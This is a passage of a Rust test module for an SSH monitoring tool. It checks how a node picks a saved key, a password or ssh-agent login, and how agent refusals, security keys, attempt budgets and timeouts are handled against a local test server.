        agent_for_monitor, agent_login_limit, classify_auth, connect_limit, log_in_with_agent, login_uses_agent,
        AgentConfig, Login, NodeAuth, AGENT_LOGIN_MIN, AGENT_LOOKUP_LIMIT, AGENT_STOPPED, IDENTITIES_ONLY,
        NO_SAVED_LOGIN,
    };
    use crate::agent_auth::tests::{agent_holding, agent_never_signing, key, security_key};
    use crate::ssh_config::IdentityAgent;
    use crate::ssh_test_server::{self, TestClient, TestServer};
    use russh::keys::PrivateKey;
    use std::sync::atomic::{AtomicUsize, Ordering};
    use std::sync::Arc;
    use std::time::Duration;

    fn node(password: Option<&str>, private_key: Option<&str>) -> NodeAuth {
        NodeAuth {
            host: "h".into(),
            port: 22,
            username: "u".into(),
            password: password.map(Into::into),
            private_key: private_key.map(Into::into),
            passphrase: None,
            proxy_type: "none".into(),
            proxy_host: None,
            proxy_port: None,
            via_agent: false,
            card: None,
            jump: None,
            name: None,
        }
    }

    #[test]
    fn a_saved_key_or_password_is_used_whatever_the_agent_setting() {
        for use_agent in [false, true] {
            let mut with_key = node(Some("pw"), Some("  KEY \n"));
            with_key.passphrase = Some("pp".into());
            assert_eq!(
                classify_auth(&with_key, use_agent),
                Ok(Login::Key { pem: "KEY".into(), passphrase: Some("pp".into()) })
            );
            // A blank key body counts as none: the password is used.
            assert_eq!(classify_auth(&node(Some("pw"), Some(" \n")), use_agent), Ok(Login::Password("pw".into())));
            assert_eq!(classify_auth(&node(Some("pw"), None), use_agent), Ok(Login::Password("pw".into())));
        }
    }

    #[test]
    fn a_node_with_nothing_saved_uses_the_agent_only_when_the_setting_is_on() {
        for empty in [node(None, None), node(Some(""), Some("  "))] {
            assert_eq!(classify_auth(&empty, true), Ok(Login::Agent));
            let err = classify_auth(&empty, false).unwrap_err();
            assert_eq!(err, NO_SAVED_LOGIN);
            assert!(err.contains("\"Use keys from an ssh-agent\""), "{err}");
        }
    }

    #[test]
    fn a_node_set_to_log_in_with_the_agent_uses_it_with_the_setting_off() {
        let agent_node = NodeAuth { via_agent: true, ..node(None, None) };
        assert_eq!(classify_auth(&agent_node, false), Ok(Login::Agent));
        assert_eq!(classify_auth(&agent_node, true), Ok(Login::Agent));
    }

    // What ~/.ssh/config says rules the agent out before any agent is asked.
    #[tokio::test]
    async fn the_config_can_rule_the_agent_out() {
        let only = AgentConfig { identities_only: true, ..AgentConfig::default() };
        assert_eq!(agent_for_monitor(&only).await.err().as_deref(), Some(IDENTITIES_ONLY));
        for setting in [IdentityAgent::Disabled, IdentityAgent::Unusable("$NOPE".into(), "NOPE isn't set".into())] {
            let config = AgentConfig { identity_agent: Some(setting), identities_only: false };
            let err = agent_for_monitor(&config).await.err().expect("no agent");
            assert!(err.starts_with("No password or key is saved for this node. "), "{err}");
            assert!(err.contains("IdentityAgent") && err.contains("so no ssh-agent is used."), "{err}");
            assert!(err.ends_with("Save a password or key to monitor it."), "{err}");
        }
    }

    /// An unauthenticated session to a server that accepts only `accept`, and
    /// its count of public keys offered.
    async fn session_to(accept: Option<&PrivateKey>) -> (russh::client::Handle<TestClient>, Arc<AtomicUsize>) {
        let server = TestServer::accepting_key(accept.map(|k| k.public_key().clone()), false);
        let offers = Arc::clone(&server.pk_offers);
        let session = ssh_test_server::handshake(server, russh::client::Config::default())
            .await
            .expect("handshake");
        (session, offers)
    }

    const LIMIT: Duration = Duration::from_secs(10);

    #[tokio::test]
    async fn the_monitor_logs_in_with_an_agents_key_and_leaves_security_keys_out() {
        let (sk, plain) = (security_key(1), key(2));
        let (mut session, offers) = session_to(Some(&plain)).await;
        let mut agent = agent_holding(&[sk, plain], false).await;
        log_in_with_agent(&mut session, "u", &mut agent, LIMIT).await.expect("logged in");
        assert_eq!(agent.untried_keys(), 0);
        assert_eq!(offers.load(Ordering::SeqCst), 1, "only the plain key is offered");
    }

    #[tokio::test]
    async fn an_agent_with_only_security_keys_offers_nothing() {
        // The server would take it: it's still not offered.
        let sk = security_key(1);
        let (mut session, offers) = session_to(Some(&sk)).await;
        let mut agent = agent_holding(&[sk], false).await;
        let err = log_in_with_agent(&mut session, "u", &mut agent, LIMIT).await.unwrap_err();
        assert!(err.message.starts_with("The test agent holds only security keys"), "{err:?}");
        assert!(!err.agent_unsigned);
        assert_eq!(offers.load(Ordering::SeqCst), 0);
    }

    #[tokio::test]
    async fn keys_the_server_turns_down_are_reported() {
        let (mut session, _) = session_to(None).await;
        let mut agent = agent_holding(&[key(1)], false).await;
        let err = log_in_with_agent(&mut session, "u", &mut agent, LIMIT).await.unwrap_err();
        assert!(err.message.starts_with("The server didn't accept the keys from the test agent."), "{err:?}");
        assert!(!err.agent_unsigned, "no prompt was shown: the agent may be asked again");
    }

    // The keys the attempt budget kept back are named, not left unexplained.
    #[tokio::test]
    async fn keys_left_untried_are_counted() {
        let keys: Vec<PrivateKey> = (1..=4).map(key).collect();
        let (mut session, offers) = session_to(None).await;
        let mut agent = agent_holding(&keys, false).await;
        let err = log_in_with_agent(&mut session, "u", &mut agent, LIMIT).await.unwrap_err();
        assert_eq!(offers.load(Ordering::SeqCst), crate::agent_auth::AGENT_MAX_ATTEMPTS);
        assert!(err.message.contains("which holds 1 more key that was not tried"), "{err:?}");
        assert!(err.message.ends_with("Save the key for this node to monitor it."), "{err:?}");
    }

    // A refused signature (a declined prompt, a locked agent) stops the agent
    // for this node, so its prompt doesn't come back at every reconnect.
    #[tokio::test]
    async fn a_refused_signature_names_the_agent_and_stops_it() {
        let a = key(1);
        let (mut session, _) = session_to(Some(&a)).await;
        let mut agent = agent_holding(&[a], true).await;
        let err = log_in_with_agent(&mut session, "u", &mut agent, LIMIT).await.unwrap_err();
        assert!(err.message.starts_with("The test agent would not sign"), "{err:?}");
        assert!(err.agent_unsigned && err.message.ends_with(AGENT_STOPPED), "{err:?}");
    }

    // An agent waiting on an approval nobody gives can't hold the poller: the
    // login ends at its limit, with an error that names the agent, and the
    // agent is stopped for this node.
    #[tokio::test]
    async fn an_agent_that_never_signs_cannot_hold_the_monitor() {
        let a = key(1);
        let (mut session, _) = session_to(Some(&a)).await;
        let mut agent = agent_never_signing(&[a]).await;
        let started = std::time::Instant::now();
        let ended = tokio::time::timeout(
            LIMIT,
            log_in_with_agent(&mut session, "u", &mut agent, Duration::from_millis(300)),
        )
        .await
        .expect("the login's own limit ends it");
        let err = ended.unwrap_err();
        assert!(err.message.starts_with("Logging in with keys from the test agent took too long:"), "{err:?}");
        assert!(err.agent_unsigned && err.message.ends_with(AGENT_STOPPED), "{err:?}");
        assert!(started.elapsed() < Duration::from_secs(5));
    }

    // The agent gets time to show its prompt even with the shortest connect
    // timeout, and its own limits end before the whole connect's: a slow
    // agent is reported as the agent, not as a server that didn't answer.
    #[test]
    fn the_agents_limits_end_before_the_connects() {
        for secs in [2, 10, 120] {
            let t = Duration::from_secs(secs);
            assert!(agent_login_limit(t) >= AGENT_LOGIN_MIN);
            assert!(agent_login_limit(t) >= t * 2);
            // Lookup, then reaching the address and the handshake, then the
            // agent's part: each bounded on its own.
            assert!(connect_limit(t, true) > AGENT_LOOKUP_LIMIT + t * 3 + agent_login_limit(t), "{secs} s");
            assert_eq!(connect_limit(t, false), t * 4, "unchanged without the agent");
        }
    }

    #[test]
    fn only_a_node_with_nothing_saved_logs_in_with_the_agent() {
        assert!(login_uses_agent(&node(None, None), true));
        assert!(!login_uses_agent(&node(None, None), false));
        assert!(!login_uses_agent(&node(Some("pw"), None), true));
        assert!(!login_uses_agent(&node(None, Some("KEY")), true));
    }
}
